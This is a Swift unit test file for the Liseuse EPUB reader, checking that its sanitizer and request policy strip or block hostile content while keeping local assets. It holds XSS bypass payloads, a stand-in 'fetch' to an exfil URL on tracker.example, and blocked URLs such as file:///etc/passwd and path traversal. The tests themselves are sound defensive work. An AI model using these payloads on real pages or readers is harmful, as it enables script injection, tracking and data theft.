import Foundation
import XCTest
@testable import Liseuse

final class EPUBSecurityAndSanitizerTests: XCTestCase {

    // MARK: - 1. EPUBResourceRequestPolicy

    func testResourceRequestPolicyAllowsOnlyMatchingLocalSchemeAndBlocksExternalOrTraversal() throws {
        let token = "a1b2c3d4-e5f6-4789-abcd-0123456789ef"
        let knownChapters: Set<String> = [
            "OEBPS/text/chapter1.xhtml",
            "OEBPS/text/chapter2.xhtml"
        ]

        // Resource URL builder + evaluation
        let chapterURL = try XCTUnwrap(
            EPUBResourceRequestPolicy.makeResourceURL(
                sessionToken: token,
                archivePath: "OEBPS/text/chapter1.xhtml"
            )
        )
        XCTAssertEqual(chapterURL.scheme, "liseuse-epub")
        XCTAssertEqual(chapterURL.host, token)
        XCTAssertEqual(
            EPUBResourceRequestPolicy.evaluateRequestURL(
                chapterURL,
                expectedSessionToken: token,
                knownChapterPaths: knownChapters
            ),
            .navigateToChapter(archivePath: "OEBPS/text/chapter1.xhtml", fragment: nil)
        )

        // Chapter navigation with fragment
        let chapterWithFragment = URL(string: "liseuse-epub://\(token)/OEBPS/text/chapter2.xhtml#section-4")
        XCTAssertEqual(
            EPUBResourceRequestPolicy.evaluateRequestURL(
                chapterWithFragment,
                expectedSessionToken: token,
                knownChapterPaths: knownChapters
            ),
            .navigateToChapter(archivePath: "OEBPS/text/chapter2.xhtml", fragment: "section-4")
        )

        // Local asset (image/CSS/font)
        let imageURL = try XCTUnwrap(
            EPUBResourceRequestPolicy.makeResourceURL(
                sessionToken: token,
                archivePath: "OEBPS/images/fig 1.png"
            )
        )
        XCTAssertEqual(
            EPUBResourceRequestPolicy.evaluateRequestURL(
                imageURL,
                expectedSessionToken: token,
                knownChapterPaths: knownChapters
            ),
            .allowLocalResource(archivePath: "OEBPS/images/fig 1.png")
        )

        // Blocked URLs: nil, external schemes, wrong token, userinfo, port, path traversal, backslash, null
        let blockedURLs: [URL?] = [
            nil,
            URL(string: "http://example.com/tracker.gif"),
            URL(string: "https://cdn.example.com/style.css"),
            URL(string: "file:///etc/passwd"),
            URL(string: "ftp://files.example.com/book.epub"),
            URL(string: "javascript:alert(1)"),
            URL(string: "data:text/html,<script>alert(1)</script>"),
            URL(string: "blob:https://example.com/uuid"),
            URL(string: "mailto:reader@example.com"),
            URL(string: "tel:+33123456789"),
            URL(string: "about:blank"),
            URL(string: "liseuse-epub://different-token/OEBPS/text/chapter1.xhtml"),
            URL(string: "liseuse-epub://user:pass@\(token)/OEBPS/text/chapter1.xhtml"),
            URL(string: "liseuse-epub://user@\(token)/OEBPS/text/chapter1.xhtml"),
            URL(string: "liseuse-epub://\(token):8080/OEBPS/text/chapter1.xhtml"),
            URL(string: "liseuse-epub://\(token)/OEBPS/../secret.txt"),
            URL(string: "liseuse-epub://\(token)/OEBPS/%2e%2e/secret.txt"),
            URL(string: "liseuse-epub://\(token)/OEBPS/%5csecret.txt"),
            URL(string: "liseuse-epub://\(token)/OEBPS/file%00.xhtml"),
            URL(string: "liseuse-epub://\(token)/")
        ]

        for blockedURL in blockedURLs {
            XCTAssertEqual(
                EPUBResourceRequestPolicy.evaluateRequestURL(
                    blockedURL,
                    expectedSessionToken: token,
                    knownChapterPaths: knownChapters
                ),
                .blockExternal,
                "Expected URL to be blocked: \(blockedURL?.absoluteString ?? "nil")"
            )
        }

        // makeResourceURL rejects invalid tokens or traversal paths
        XCTAssertNil(EPUBResourceRequestPolicy.makeResourceURL(sessionToken: "", archivePath: "OEBPS/a.xhtml"))
        XCTAssertNil(EPUBResourceRequestPolicy.makeResourceURL(sessionToken: "bad/token", archivePath: "OEBPS/a.xhtml"))
        XCTAssertNil(EPUBResourceRequestPolicy.makeResourceURL(sessionToken: token, archivePath: "../etc/passwd"))
    }

    func testResourceMIMETypes() {
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/text/ch1.xhtml"), "text/html; charset=utf-8")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/text/ch1.html"), "text/html; charset=utf-8")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/styles/book.css"), "text/css; charset=utf-8")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/images/cover.jpg"), "image/jpeg")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/images/fig.png"), "image/png")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/images/anim.gif"), "image/gif")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/images/photo.webp"), "image/webp")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/images/vector.svg"), "image/svg+xml")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/fonts/serif.ttf"), "font/ttf")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/fonts/serif.otf"), "font/otf")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/fonts/serif.woff"), "font/woff")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/fonts/serif.woff2"), "font/woff2")
        XCTAssertEqual(EPUBResourceRequestPolicy.mimeType(for: "OEBPS/data/raw.bin"), "application/octet-stream")
    }

    // MARK: - 2. HTML & CSS Offline Sanitization

    func testSanitizeChapterHTMLStripsActiveAndExternalContentWhilePreservingLocalAssets() {
        let rawXHTML = """
        <?xml version="1.0" encoding="UTF-8"?>
        <html xmlns="http://www.w3.org/1999/xhtml">
          <head>
            <title>Chapitre Test</title>
            <base href="https://evil.example/"/>
            <meta http-equiv="refresh" content="0;url=https://evil.example/redirect"/>
            <meta http-equiv="Content-Security-Policy" content="default-src *"/>
            <link rel="stylesheet" href="https://cdn.example/a.css"/>
            <link rel="stylesheet" href="book.css"/>
            <style>
              @import url("https://cdn.example/remote.css");
              body { background-image: url("http://tracker.example/bg.png"); }
              .local { background-image: url("../images/ornament.png"); }
            </style>
            <script>alert('xss-head');</script>
          </head>
          <body onload="evilInit()">
            <h1 onclick="steal()">Titre du Chapitre</h1>
            <iframe src="https://evil.example/frame"></iframe>
            <object data="https://evil.example/payload.swf"></object>
            <embed src="https://evil.example/embed.bin"/>
            <img src="https://tracker.example/p.gif" onerror="beacon()"/>
            <img src="../images/fig.png" alt="Illustration locale"/>
            <a href="javascript:alert(1)">Lien piégé</a>
            <a href="chapter2.xhtml#sec1">Chapitre suivant</a>
            <script type="text/javascript">
              fetch("https://tracker.example/exfil");
            </script>
          </body>
        </html>
        """

        let typography = EPUBTypographySettings(
            theme: .papier,
            fontFamily: .serif,
            fontSizePoints: 18.0,
            lineSpacing: .normal,
            twoColumns: false
        )

        let sanitized = EPUBContentSanitizer.sanitizeChapterHTML(
            rawXHTML,
            chapterArchivePath: "OEBPS/text/chapter1.xhtml",
            sessionToken: "session-token",
            typography: typography
        )
        let lower = sanitized.lowercased()

        // Active / dangerous elements & attributes removed
        XCTAssertFalse(lower.contains("<script"))
        XCTAssertFalse(lower.contains("xss-head"))
        XCTAssertFalse(lower.contains("<iframe"))
        XCTAssertFalse(lower.contains("<object"))
        XCTAssertFalse(lower.contains("<embed"))
        XCTAssertFalse(lower.contains("<base"))
        XCTAssertFalse(lower.contains("http-equiv=\"refresh\""))
        XCTAssertFalse(lower.contains("default-src *"))
        XCTAssertFalse(lower.contains("onload="))
        XCTAssertFalse(lower.contains("onclick="))
        XCTAssertFalse(lower.contains("onerror="))
        XCTAssertFalse(lower.contains("javascript:"))

        // External trackers / stylesheets / URLs removed
        XCTAssertFalse(lower.contains("https://tracker.example"))
        XCTAssertFalse(lower.contains("http://tracker.example"))
        XCTAssertFalse(lower.contains("https://cdn.example"))
        XCTAssertFalse(lower.contains("https://evil.example"))

        // Internal relative EPUB assets & links preserved
        XCTAssertTrue(sanitized.contains(#"href="book.css""#))
        XCTAssertTrue(sanitized.contains(#"src="../images/fig.png""#))
        XCTAssertTrue(sanitized.contains(#"url("../images/ornament.png")"#))
        XCTAssertTrue(sanitized.contains(#"href="chapter2.xhtml#sec1""#))
        XCTAssertTrue(sanitized.contains("Titre du Chapitre"))

        // Strict CSP & reader stylesheet injected
        XCTAssertTrue(sanitized.contains("default-src 'none'"))
        XCTAssertTrue(sanitized.contains("script-src 'none'"))
        XCTAssertTrue(sanitized.contains("connect-src 'none'"))
        XCTAssertTrue(sanitized.contains("form-action 'none'"))
        XCTAssertTrue(sanitized.contains("img-src liseuse-epub: data:"))
        XCTAssertTrue(sanitized.contains(#"<style id="liseuse-reader-style">"#))
    }

    func testSanitizeChapterHTMLNeutralizesAdversarialBypassVectors() {
        let typography = EPUBTypographySettings()

        // 0. Strict CSP includes form-action 'none'
        XCTAssertTrue(EPUBContentSanitizer.strictContentSecurityPolicy.contains("form-action 'none';"))

        // 1. Unbalanced quote trap: stray '"' in unquoted attribute must not swallow '>'
        let unbalancedQuoteHTML = #"<p title=a"><img src=x onerror=alert(1)>"#
        let sanitizedUnbalanced = EPUBContentSanitizer.sanitizeChapterHTML(
            unbalancedQuoteHTML,
            chapterArchivePath: "OEBPS/ch.xhtml",
            sessionToken: "tok",
            typography: typography
        )
        XCTAssertFalse(sanitizedUnbalanced.lowercased().contains("onerror"))
        XCTAssertTrue(sanitizedUnbalanced.contains(#"<p title="a&quot;">"#))
        XCTAssertTrue(sanitizedUnbalanced.contains(#"<img src="x">"#))

        // 2. Unquoted embedded-quote attribute breakout
        let breakoutUnclosedHTML = #"<a title=x"onmouseover=alert(1);// y=">lien</a>"#
        let sanitizedBreakoutUnclosed = EPUBContentSanitizer.sanitizeChapterHTML(
            breakoutUnclosedHTML,
            chapterArchivePath: "OEBPS/ch.xhtml",
            sessionToken: "tok",
            typography: typography
        )
        // Unclosed quote in y=" fails closed by escaping '<' so no <a> tag or onmouseover attribute exists
        XCTAssertFalse(sanitizedBreakoutUnclosed.lowercased().contains("<a "))
        XCTAssertTrue(sanitizedBreakoutUnclosed.contains("&lt;a "))

        let breakoutClosedHTML = #"<a title=x"onmouseover=alert(1);// y="ok">lien</a>"#
        let sanitizedBreakoutClosed = EPUBContentSanitizer.sanitizeChapterHTML(
            breakoutClosedHTML,
            chapterArchivePath: "OEBPS/ch.xhtml",
            sessionToken: "tok",
            typography: typography
        )
        XCTAssertTrue(sanitizedBreakoutClosed.contains(#"title="x&quot;onmouseover=alert(1);//""#))
        XCTAssertFalse(sanitizedBreakoutClosed.contains(#""onmouseover="#))

        let breakoutFollowupHTML = #"<a title=x"onmouseover=alert(1);// y="><p id="p1">suite</p>"#
        let sanitizedBreakoutFollowup = EPUBContentSanitizer.sanitizeChapterHTML(
            breakoutFollowupHTML,
            chapterArchivePath: "OEBPS/ch.xhtml",
            sessionToken: "tok",
            typography: typography
        )
        XCTAssertTrue(sanitizedBreakoutFollowup.contains(#"title="x&quot;onmouseover=alert(1);//""#))
        XCTAssertFalse(sanitizedBreakoutFollowup.contains(#""onmouseover="#))

        // 3. --!> comment termination trap (and unclosed comment fail-closed)
        let commentTrapHTML = #"<!-- x --!><img src="https://evil.example/t.gif" onerror="alert(1)"> -->"#
        let sanitizedCommentTrap = EPUBContentSanitizer.sanitizeChapterHTML(
            commentTrapHTML,
            chapterArchivePath: "OEBPS/ch.xhtml",
            sessionToken: "tok",
            typography: typography
        )
        let lowerCommentTrap = sanitizedCommentTrap.lowercased()
        XCTAssertFalse(lowerCommentTrap.contains("https://evil.example"))
        XCTAssertFalse(lowerCommentTrap.contains("onerror"))
        XCTAssertFalse(lowerCommentTrap.contains("<!--"))

        let unclosedCommentHTML = #"<p>ok</p><!-- unclosed <script>alert(1)</script><img src="https://evil.example/x.png">"#
        let sanitizedUnclosedComment = EPUBContentSanitizer.sanitizeChapterHTML(
            unclosedCommentHTML,
            chapterArchivePath: "OEBPS/ch.xhtml",
            sessionToken: "tok",
            typography: typography
        )
        XCTAssertTrue(sanitizedUnclosedComment.contains("<p>ok</p>"))
        XCTAssertFalse(sanitizedUnclosedComment.lowercased().contains("<script"))
        XCTAssertFalse(sanitizedUnclosedComment.lowercased().contains("evil.example"))

        // 4. Entity-encoded URI schemes (decimal, hex, named entities, control/whitespace)
        let entityURIHTML = """
        <a href="&#106;avascript:alert(1)">x</a>
        <a href="java&#x09;script&colon;alert(2)">y</a>
        <img src="&#104;ttp://tracker.example/p.png">
        <img src="&#x68;ttps://tracker.example/p.png">
        <img src="&sol;&sol;tracker.example/proto.png">
        """
        let sanitizedEntityURI = EPUBContentSanitizer.sanitizeChapterHTML(
            entityURIHTML,
            chapterArchivePath: "OEBPS/ch.xhtml",
            sessionToken: "tok",
            typography: typography
        )
        let lowerEntityURI = sanitizedEntityURI.lowercased()
        XCTAssertFalse(lowerEntityURI.contains("javascript:"))
        XCTAssertFalse(lowerEntityURI.contains("&#106;"))
        XCTAssertFalse(lowerEntityURI.contains("alert(1)"))
        XCTAssertFalse(lowerEntityURI.contains("alert(2)"))
        XCTAssertFalse(lowerEntityURI.contains("tracker.example"))
        XCTAssertTrue(sanitizedEntityURI.contains(##"<a href="#">x</a>"##))
        XCTAssertTrue(sanitizedEntityURI.contains(##"<a href="#">y</a>"##))

        // 5. Nested tag reassembly
        let nestedReassemblyHTML = """
        <emb<embed>ed src="x">
        <ba<base>se href="https://evil.example/">
        <obj<object></object>ect data="x">
        <scr<script>ipt>alert(1)</scr</script>ipt>
        """
        let sanitizedNested = EPUBContentSanitizer.sanitizeChapterHTML(
            nestedReassemblyHTML,
            chapterArchivePath: "OEBPS/ch.xhtml",
            sessionToken: "tok",
            typography: typography
        )
        let lowerNested = sanitizedNested.lowercased()
        XCTAssertFalse(lowerNested.contains("<embed"))
        XCTAssertFalse(lowerNested.contains("<base"))
        XCTAssertFalse(lowerNested.contains("<object"))
        XCTAssertFalse(lowerNested.contains("<script"))

        // 6. Unclosed <script> linear-time safety (500 unclosed tags)
        let manyUnclosedScripts = String(repeating: "<script>alert(1);", count: 500)
        let startTime = Date()
        let sanitizedManyScripts = EPUBContentSanitizer.sanitizeChapterHTML(
            manyUnclosedScripts,
            chapterArchivePath: "OEBPS/ch.xhtml",
            sessionToken: "tok",
            typography: typography
        )
        let elapsed = Date().timeIntervalSince(startTime)
        XCTAssertFalse(sanitizedManyScripts.lowercased().contains("<script"))
        XCTAssertFalse(sanitizedManyScripts.lowercased().contains("alert(1)"))
        XCTAssertLessThan(elapsed, 2.0)

        let manyUnclosedOpenTagScripts = String(repeating: "<script ", count: 500)
        let sanitizedManyOpenTagScripts = EPUBContentSanitizer.sanitizeChapterHTML(
            manyUnclosedOpenTagScripts,
            chapterArchivePath: "OEBPS/ch.xhtml",
            sessionToken: "tok",
            typography: typography
        )
        XCTAssertFalse(sanitizedManyOpenTagScripts.lowercased().contains("<script"))

        // 7. Nested @import inside <style> (idempotent CSS sanitization + zero '<' in <style> body)
        let nestedImportStyleHTML = #"<style></style@import @import @import "https://a"; "https://b"; "https://c";><script>alert(1)</script></style>"#
        let sanitizedNestedImportStyle = EPUBContentSanitizer.sanitizeChapterHTML(
            nestedImportStyleHTML,
            chapterArchivePath: "OEBPS/ch.xhtml",
            sessionToken: "tok",
            typography: typography
        )
        let lowerNestedImportStyle = sanitizedNestedImportStyle.lowercased()
        XCTAssertFalse(lowerNestedImportStyle.contains("<script"))
        XCTAssertFalse(lowerNestedImportStyle.contains("https://"))

        // 8. Foreign-content <svg><style> injection
        let svgStyleImgHTML = #"<svg><style><img src=x onerror=alert(1)></style></svg>"#
        let sanitizedSVGStyleImg = EPUBContentSanitizer.sanitizeChapterHTML(
            svgStyleImgHTML,
            chapterArchivePath: "OEBPS/ch.xhtml",
            sessionToken: "tok",
            typography: typography
        )
        let lowerSVGStyleImg = sanitizedSVGStyleImg.lowercased()
        XCTAssertFalse(lowerSVGStyleImg.contains("<img"))
        XCTAssertFalse(lowerSVGStyleImg.contains("<script"))
        XCTAssertFalse(lowerSVGStyleImg.contains("onerror="))

        let svgStyleScriptHTML = #"<svg><style><script>alert(1)</script></style></svg>"#
        let sanitizedSVGStyleScript = EPUBContentSanitizer.sanitizeChapterHTML(
            svgStyleScriptHTML,
            chapterArchivePath: "OEBPS/ch.xhtml",
            sessionToken: "tok",
            typography: typography
        )
        let lowerSVGStyleScript = sanitizedSVGStyleScript.lowercased()
        XCTAssertFalse(lowerSVGStyleScript.contains("<img"))
        XCTAssertFalse(lowerSVGStyleScript.contains("<script"))
        XCTAssertFalse(lowerSVGStyleScript.contains("onerror="))

        // 9. Entity-encoded external url() in inline style attribute (single + 5-level &amp; + & escaping)
        let entityInlineStyleHTML = #"<p style="background:url(&#104;ttps://tracker.example/x.png)">ok</p>"#
        let sanitizedEntityInlineStyle = EPUBContentSanitizer.sanitizeChapterHTML(
            entityInlineStyleHTML,
            chapterArchivePath: "OEBPS/ch.xhtml",
            sessionToken: "tok",
            typography: typography
        )
        XCTAssertFalse(sanitizedEntityInlineStyle.lowercased().contains("tracker.example"))
        XCTAssertTrue(sanitizedEntityInlineStyle.contains(">ok</p>"))

        let deepEntityInlineStyleHTML = #"<p style="background:url(&amp;amp;amp;amp;amp;#104;ttps://tracker.example/x.png)">ok</p>"#
        let sanitizedDeepEntityInlineStyle = EPUBContentSanitizer.sanitizeChapterHTML(
            deepEntityInlineStyleHTML,
            chapterArchivePath: "OEBPS/ch.xhtml",
            sessionToken: "tok",
            typography: typography
        )
        XCTAssertFalse(sanitizedDeepEntityInlineStyle.lowercased().contains("tracker.example"))
        XCTAssertTrue(sanitizedDeepEntityInlineStyle.contains(">ok</p>"))

        let ampersandInlineStyleHTML = #"<p style="content:'a & b'">ok</p>"#
        let sanitizedAmpersandInlineStyle = EPUBContentSanitizer.sanitizeChapterHTML(
            ampersandInlineStyleHTML,
            chapterArchivePath: "OEBPS/ch.xhtml",
            sessionToken: "tok",
            typography: typography
        )
        XCTAssertTrue(sanitizedAmpersandInlineStyle.contains(#"style="content:'a &amp; b'""#))
    }

    func testSanitizeCSSStripsExternalImportsAndURLsWhilePreservingRelativeAssets() {
        let rawCSS = """
        @import url("https://fonts.example/serif.css");
        @import 'http://cdn.example/reset.css';
        @import "//cdn.example/proto-relative.css";
        @import url("local-reset.css");
        .hero {
          background-image: url("https://tracker.example/pixel.gif");
        }
        .bad-http {
          background: url(http://tracker.example/a.png);
        }
        .local-art {
          background-image: url("../images/chapter-head.png");
        }
        """

        let cleaned = EPUBContentSanitizer.sanitizeCSS(rawCSS)
        let lower = cleaned.lowercased()

        XCTAssertFalse(lower.contains("https://fonts.example"))
        XCTAssertFalse(lower.contains("http://cdn.example"))
        XCTAssertFalse(lower.contains("//cdn.example"))
        XCTAssertFalse(lower.contains("https://tracker.example"))
        XCTAssertFalse(lower.contains("http://tracker.example"))
        XCTAssertTrue(cleaned.contains(#"@import url("local-reset.css");"#))
        XCTAssertTrue(cleaned.contains(#"url("../images/chapter-head.png")"#))
    }

    func testSanitizeChapterHTMLWrapsFragmentWithoutHeadTag() {
        let fragment = "<p>Paragraphe isolé sans balise head.</p><script>bad()</script>"
        let sanitized = EPUBContentSanitizer.sanitizeChapterHTML(
            fragment,
            chapterArchivePath: "OEBPS/ch1.xhtml",
            sessionToken: "tok",
            typography: EPUBTypographySettings()
        )

        XCTAssertTrue(sanitized.contains("<head>"))
        XCTAssertTrue(sanitized.contains("default-src 'none'"))
        XCTAssertTrue(sanitized.contains(#"<style id="liseuse-reader-style">"#))
        XCTAssertTrue(sanitized.contains("Paragraphe isolé sans balise head."))
        XCTAssertFalse(sanitized.lowercased().contains("<script"))
    }

    func testSanitizeChapterHTMLExpandsSelfClosingNonVoidElementsAndPreservesEPUB2CDATAStyles() {
        let typography = EPUBTypographySettings()

        // 1. XML self-closing non-void elements expand to explicit open+close tags for text/html,
        // while HTML void elements remain void without bogus closing tags.
        let selfClosingXHTML = #"<head><title/></head><body><p><a id="a"/>Texte</p><span class="sc" /><br/><svg><path d="M0 0"/><linearGradient id="g"/></svg></body>"#
        let sanitizedSelfClosing = EPUBContentSanitizer.sanitizeChapterHTML(
            selfClosingXHTML,
            chapterArchivePath: "OEBPS/ch1.xhtml",
            sessionToken: "tok",
            typography: typography
        )

        XCTAssertTrue(sanitizedSelfClosing.contains("<title></title>"))
        XCTAssertFalse(sanitizedSelfClosing.contains("<title/>"))
        XCTAssertFalse(sanitizedSelfClosing.contains("<title />"))
        XCTAssertTrue(sanitizedSelfClosing.contains(#"<a id="a"></a>Texte"#))
        XCTAssertTrue(sanitizedSelfClosing.contains(#"<span class="sc"></span>"#))
        XCTAssertTrue(sanitizedSelfClosing.contains("<br />"))
        XCTAssertFalse(sanitizedSelfClosing.lowercased().contains("</br>"))
        XCTAssertTrue(sanitizedSelfClosing.contains(#"<path d="M0 0"></path>"#))
        XCTAssertTrue(sanitizedSelfClosing.contains(#"<linearGradient id="g"></linearGradient>"#))

        // 2. EPUB 2 CDATA-wrapped inline <style> rules are preserved while active/external payloads remain neutralized.
        let epub2CDATAHTML = """
        <html>
          <head>
            <style>/*<![CDATA[*/
              @import url("https://cdn.example/remote.css");
              p { text-indent: 1.2em; }
              <script>alert(1)</script>
            /*]]>*/</style>
          </head>
          <body><p>Chapitre EPUB 2</p></body>
        </html>
        """
        let sanitizedCDATA = EPUBContentSanitizer.sanitizeChapterHTML(
            epub2CDATAHTML,
            chapterArchivePath: "OEBPS/ch2.xhtml",
            sessionToken: "tok",
            typography: typography
        )
        let lowerCDATA = sanitizedCDATA.lowercased()

        XCTAssertTrue(sanitizedCDATA.contains("text-indent: 1.2em;"))
        XCTAssertFalse(sanitizedCDATA.contains("<![CDATA["))
        XCTAssertFalse(sanitizedCDATA.contains("]]>"))
        XCTAssertFalse(lowerCDATA.contains("@import"))
        XCTAssertFalse(lowerCDATA.contains("https://cdn.example"))
        XCTAssertFalse(lowerCDATA.contains("<script"))

        // CDATA wrapper cannot be used to split/smuggle @import past CSS sanitization.
        let smuggledCDATAHTML = #"<style>@imp<![CDATA[ort url("https://evil.example/a.css"); p { margin: 0; }</style>"#
        let sanitizedSmuggledCDATA = EPUBContentSanitizer.sanitizeChapterHTML(
            smuggledCDATAHTML,
            chapterArchivePath: "OEBPS/ch3.xhtml",
            sessionToken: "tok",
            typography: typography
        )
        XCTAssertFalse(sanitizedSmuggledCDATA.lowercased().contains("@import"))
        XCTAssertFalse(sanitizedSmuggledCDATA.lowercased().contains("https://evil.example"))
        XCTAssertTrue(sanitizedSmuggledCDATA.contains("margin: 0;"))
    }

    // MARK: - 3. Editorial Typography CSS & French Display Helpers

    func testBuildReaderCSSEmitsExactEditorialThemesFontsAndClampedSizes() {
        // French display helpers
        XCTAssertEqual(ReaderFontFamily.serif.displayName, "Serif")
        XCTAssertEqual(ReaderFontFamily.sansSerif.displayName, "Sans-serif")
        XCTAssertEqual(ReaderFontFamily.dyslexic.displayName, "Lisible")
        XCTAssertEqual(ReaderLineSpacing.compact.displayName, "Compact")
        XCTAssertEqual(ReaderLineSpacing.normal.displayName, "Normal")
        XCTAssertEqual(ReaderLineSpacing.relaxed.displayName, "Aéré")

        // Papier + Serif + Compact
        let papierCSS = EPUBContentSanitizer.buildReaderCSS(
            EPUBTypographySettings(
                theme: .papier,
                fontFamily: .serif,
                fontSizePoints: 8.0, // clamped to 13.0
                lineSpacing: .compact,
                twoColumns: false
            )
        )
        XCTAssertTrue(papierCSS.contains("#FAF8F4"))
        XCTAssertTrue(papierCSS.contains("#1C1B18"))
        XCTAssertTrue(papierCSS.contains("Iowan Old Style"))
        XCTAssertTrue(papierCSS.contains("font-size: 13.0px !important;"))
        XCTAssertTrue(papierCSS.contains("line-height: 1.28 !important;"))

        // Sépia + Sans-serif + Normal
        let sepiaCSS = EPUBContentSanitizer.buildReaderCSS(
            EPUBTypographySettings(
                theme: .sepia,
                fontFamily: .sansSerif,
                fontSizePoints: 18.0,
                lineSpacing: .normal,
                twoColumns: false
            )
        )
        XCTAssertTrue(sepiaCSS.contains("#F4ECD8"))
        XCTAssertTrue(sepiaCSS.contains("#1C1B18"))
        XCTAssertTrue(sepiaCSS.contains("-apple-system"))
        XCTAssertTrue(sepiaCSS.contains("font-size: 18.0px !important;"))
        XCTAssertTrue(sepiaCSS.contains("line-height: 1.58 !important;"))

        // Nuit + Lisible (Dyslexic) + Aéré — preserves images WITHOUT invert()
        let nuitCSS = EPUBContentSanitizer.buildReaderCSS(
            EPUBTypographySettings(
                theme: .nuit,
                fontFamily: .dyslexic,
                fontSizePoints: 99.0, // clamped to 32.0
                lineSpacing: .relaxed,
                twoColumns: true
            )
        )
        XCTAssertTrue(nuitCSS.contains("#141413"))
        XCTAssertTrue(nuitCSS.contains("#EDEAE2"))
        XCTAssertTrue(nuitCSS.contains("Atkinson Hyperlegible"))
        XCTAssertTrue(nuitCSS.contains("letter-spacing: 0.03em;"))
        XCTAssertTrue(nuitCSS.contains("word-spacing: 0.08em;"))
        XCTAssertTrue(nuitCSS.contains("font-size: 32.0px !important;"))
        XCTAssertTrue(nuitCSS.contains("line-height: 1.90 !important;"))
        XCTAssertTrue(nuitCSS.contains("opacity: 0.92;"))
        XCTAssertFalse(nuitCSS.lowercased().contains("invert"))
    }
}
